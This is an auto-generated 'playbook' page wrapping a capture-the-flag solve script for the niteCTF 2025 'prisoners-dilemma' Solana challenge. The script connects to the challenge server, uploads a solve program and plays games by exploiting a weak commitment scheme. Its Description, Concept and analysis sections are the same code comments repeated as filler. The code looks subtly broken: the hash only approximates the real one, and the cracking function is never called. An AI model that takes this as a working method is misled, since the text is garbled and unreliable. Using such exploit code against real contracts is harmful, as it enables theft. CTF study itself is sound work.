# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-777558149658033A`
> Repository: Cryptonite-MIT/niteCTF-2025
> Original path: web3/prisoners-dilemma/solution/solve.py
> Source: https://github.com/Cryptonite-MIT/niteCTF-2025/blob/4843a9002bdabb7897a5a3d6ec8e225999dabf55/web3/prisoners-dilemma/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** NiteCTF 2025
**Difficulty:** 

## Description

context.log_level = 'debug' # Simulate Rust's DefaultHasher behavior (SipHash13) # Using a simple hash that approximates the behavior # Convert to 8-byte little-endian format, then pad to 32 bytes

## Concept

context.log_level = 'debug' # Simulate Rust's DefaultHasher behavior (SipHash13) # Using a simple hash that approximates the behavior # Convert to 8-byte little-endian format, then pad to 32 bytes

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- miscellaneous
- Rust

## Tools

pwntools

## Phases

### analysis: Review the documented script

context.log_level = 'debug' # Simulate Rust's DefaultHasher behavior (SipHash13) # Using a simple hash that approximates the behavior # Convert to 8-byte little-endian format, then pad to 32 bytes

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
import os

os.system("cargo build-sbf")

from pwn import *
from solders.pubkey import Pubkey as PublicKey
from solders.system_program import ID
import base58
import struct

# context.log_level = 'debug'

host = args.HOST or "localhost"
port = args.PORT or 5002

def create_commitment(choice, player_address_bytes):
    """Recreate the flawed commitment scheme using Rust's DefaultHasher logic"""
    data = bytes([choice]) + player_address_bytes
    # Simulate Rust's DefaultHasher behavior (SipHash13)
    # Using a simple hash that approximates the behavior
    hash_value = 0
    for byte in data:
        hash_value = hash_value * 31 + byte
    # Convert to 8-byte little-endian format, then pad to 32 bytes
    hash_bytes = struct.pack("<Q", hash_value & 0xFFFFFFFFFFFFFFFF)
    return hash_bytes + b"\x00" * 24

def crack_commitment(commitment, player_address):
    """Crack the commitment by trying both choices"""
    player_bytes = bytes(player_address)

    # Try choice = 0 (Split)
    commitment_split = create_commitment(0, player_bytes)

    # Try choice = 1 (Steal)
    commitment_steal = create_commitment(1, player_bytes)

    # Compare first 8 bytes (where the actual hash is stored)
    if commitment_split[:8] == commitment[:8]:
        return 0  # Split
    elif commitment_steal[:8] == commitment[:8]:
        return 1  # Steal
    else:
        return None  # Shouldn't happen

r = remote(host, port)
solve = open("target/deploy/solchal_solve.so", "rb").read()

# Send solve program
r.recvuntil(b"program pubkey: ")
# Generate a random pubkey for our solve program
import random

solve_pubkey = PublicKey(random.randbytes(32))
r.sendline(str(solve_pubkey).encode())
r.recvuntil(b"program len: ")
r.sendline(str(len(solve)).encode())
r.send(solve)

# Get game info
r.recvuntil(b"program: ")
program = PublicKey(base58.b58decode(r.recvline().strip().decode()))
r.recvuntil(b"player_one: ")
player_one = PublicKey(base58.b58decode(r.recvline().strip().decode()))
r.recvuntil(b"player_two: ")
player_two = PublicKey(base58.b58decode(r.recvline().strip().decode()))

print(f"Program: {program}")
print(f"Player One: {player_one}")
print(f"Player Two: {player_two}")

# Play 10 games, exploiting the commitment scheme
for game_num in range(10):
    print(f"\n=== Game {game_num + 1} ===")

    r.recvuntil(b"Game ")
    game_info = r.recvline().decode().strip()
    print(f"Game info: {game_info}")

    # Get the actual game account address from server
    r.recvuntil(b"game_account: ")
    game_account_str = r.recvline().decode().strip()
    game_account = PublicKey(base58.b58decode(game_account_str))
    print(f"Game account: {game_account}")

    # Wait for solve instruction prompt
    r.recvuntil(b"num accounts: ")
    r.sendline(b"4")  # Number of accounts: game, player_two, system_program, challenge_program

    # Send accounts: game, player_two, system_program, challenge_program
    r.sendline(b"w " + str(game_account).encode())  # Game account (writable)
    r.sendline(b"sw " + str(player_two).encode())  # Player two (signer, writable)
    r.sendline(b"r " + str(ID).encode())  # System program (readonly)
    r.sendline(b"r " + str(program).encode())  # Challenge program (readonly)

    r.recvuntil(b"ix len: ")
    r.sendline(b"0")  # No instruction data needed

    # Print result
    result = r.recvline().decode().strip()
    print(result)

# Get results
leak = r.recvuntil(b"Flag: ")
print(leak)
r.stream()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `Cryptonite-MIT/niteCTF-2025`
- Path: `web3/prisoners-dilemma/solution/solve.py`
- Commit: `4843a9002bdabb7897a5a3d6ec8e225999dabf55`
- URL: https://github.com/Cryptonite-MIT/niteCTF-2025/blob/4843a9002bdabb7897a5a3d6ec8e225999dabf55/web3/prisoners-dilemma/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
